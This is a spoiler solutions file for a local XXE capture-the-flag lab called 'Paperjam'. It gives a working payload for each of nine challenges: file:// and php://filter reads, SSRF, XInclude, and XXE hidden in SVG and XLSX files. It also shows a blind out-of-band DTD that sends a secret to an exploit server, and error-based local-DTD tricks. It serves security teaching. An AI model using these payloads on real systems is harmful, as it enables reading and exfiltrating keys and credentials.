# Solutions · XML external entities (Paperjam)

Spoilers. Flags are random for every new container, so this file shows where each one lives and
how to reach it. `tests/solve.py` does the same over HTTP.

App: `http://127.0.0.1:8160` · Exploit server: `http://localhost:8161`

Requests go to `/svc/<tool>`. For example:

```bash
curl -s http://127.0.0.1:8160/svc/invoice -H 'Content-Type: application/xml' --data-binary @request.xml
```

| # | Challenge | Tool | Technique | Secret |
|---|-----------|------|-----------|--------|
| 1 | Invoice check | `invoice` | in-band, `file://` | `/etc/paperjam/invoice/signing.key` |
| 2 | Printer status | `status` | in-band, `http://` | spooler admin at `http://127.0.0.1:9171/` |
| 3 | Template preview | `template` | `php://filter` | `/srv/paperjam/template/mail.php` |
| 4 | Stamp a document | `stamp` | XInclude | `/etc/paperjam/stamp/seal.txt` |
| 5 | Upload a logo | `logo` | SVG | `/etc/paperjam/logo/watermark.key` |
| 6 | Get a quote | `quote` | XML instead of JSON | `/etc/paperjam/quote/pricing.key` |
| 7 | Import contacts | `contacts` | XLSX | `/etc/paperjam/contacts/crm.token` |
| 8 | Bulk import | `bulk` | blind, external DTD | `/etc/paperjam/bulk/queue.secret` |
| 9 | Archive | `archive` | blind, error-based, local DTD | `/etc/paperjam/archive/vault.key` |

---

## 1 · Invoice check

The customer comes back in the answer.

```xml
<?xml version="1.0"?>
<!DOCTYPE r [<!ENTITY x SYSTEM "file:///etc/paperjam/invoice/signing.key">]>
<invoice><number>1</number><customer>&x;</customer><total>1</total></invoice>
```

## 2 · Printer status

`/about` gives the address of the spooler. The printer's name comes back.

```xml
<?xml version="1.0"?>
<!DOCTYPE r [<!ENTITY x SYSTEM "http://127.0.0.1:9171/">]>
<status><printer>&x;</printer></status>
```

## 3 · Template preview

`file:///srv/paperjam/template/mail.php` gives an empty title: the PHP file is not well-formed
XML. Read it through a filter and decode the title:

```xml
<?xml version="1.0"?>
<!DOCTYPE r [<!ENTITY x SYSTEM "php://filter/convert.base64-encode/resource=/srv/paperjam/template/mail.php">]>
<template><title>&x;</title><body>b</body></template>
```

## 4 · Stamp a document

The note is placed inside `<document xmlns:xi="http://www.w3.org/2001/XInclude">...<note>HERE</note></document>`,
and the server runs XInclude on the result.

```bash
curl -s http://127.0.0.1:8160/svc/stamp \
  --data-urlencode 'note=<xi:include parse="text" href="file:///etc/paperjam/stamp/seal.txt"/>'
```

If the prefix were not declared for you, declare it yourself:
`<a xmlns:xi="http://www.w3.org/2001/XInclude"><xi:include .../></a>`.

## 5 · Upload a logo

The answer quotes the `<title>` of the SVG.

```xml
<?xml version="1.0"?>
<!DOCTYPE svg [<!ENTITY x SYSTEM "file:///etc/paperjam/logo/watermark.key">]>
<svg xmlns="http://www.w3.org/2000/svg" width="120" height="40"><title>&x;</title></svg>
```

```bash
curl -s http://127.0.0.1:8160/svc/logo -H 'Content-Type: image/svg+xml' --data-binary @logo.svg
```

## 6 · Get a quote

The API answers JSON to JSON. With `Content-Type: application/xml` it parses XML and the client
comes back:

```xml
<?xml version="1.0"?>
<!DOCTYPE r [<!ENTITY x SYSTEM "file:///etc/paperjam/quote/pricing.key">]>
<quote><client>&x;</client><pages>10</pages><paper>A5</paper></quote>
```

## 7 · Import contacts

The importer reads `xl/sharedStrings.xml` from the workbook and lists the first cells.

```bash
cd "$(mktemp -d)" && mkdir -p book/xl && cd book
cat > xl/sharedStrings.xml <<'XML'
<?xml version="1.0"?>
<!DOCTYPE r [<!ENTITY x SYSTEM "file:///etc/paperjam/contacts/crm.token">]>
<sst xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main"><si><t>&x;</t></si></sst>
XML
zip -r ../evil.xlsx . && cd ..
curl -s http://127.0.0.1:8160/svc/contacts --data-binary @evil.xlsx \
  -H 'Content-Type: application/vnd.openxmlformats-officedocument.spreadsheetml.sheet'
```

## 8 · Bulk import

Always "Queued". Store this on the exploit server as `/evil.dtd`:

```
<!ENTITY % file SYSTEM "php://filter/convert.base64-encode/resource=/etc/paperjam/bulk/queue.secret">
<!ENTITY % wrap "<!ENTITY &#x25; send SYSTEM 'http://localhost:8161/x?d=%file;'>">
%wrap;
%send;
```

and send:

```xml
<?xml version="1.0"?>
<!DOCTYPE batch [<!ENTITY % ext SYSTEM "http://localhost:8161/evil.dtd"> %ext;]>
<batch/>
```

The log of the exploit server shows `/x?d=...`: decode the base64.

## 9 · Archive

Nothing is echoed and the service has no network, so no DTD of yours can be loaded. It does
show the parser's complaints, and `/usr/share/paperjam/dtd/invoice.dtd` is on its disk:

```
<!ENTITY % currencies '<!ENTITY eur "&#8364;"> ...'>
%currencies;
```

Define `currencies` yourself before loading that file. Your text is then read as part of an
external DTD, where an entity may be built from another one:

```xml
<?xml version="1.0"?>
<!DOCTYPE invoice [
  <!ENTITY % local SYSTEM "file:///usr/share/paperjam/dtd/invoice.dtd">
  <!ENTITY % currencies '
    <!ENTITY &#x25; file SYSTEM "file:///etc/paperjam/archive/vault.key">
    <!ENTITY &#x25; wrap "<!ENTITY &#x26;#x25; fail SYSTEM &#x27;file:///nowhere/&#x25;file;&#x27;>">
    &#x25;wrap;
    &#x25;fail;
  '>
  %local;
]>
<invoice><number>1</number><customer>c</customer><total>1</total></invoice>
```

The answer is `Rejected by the archive: Invalid URI: file:///nowhere/FLAG{...}`.
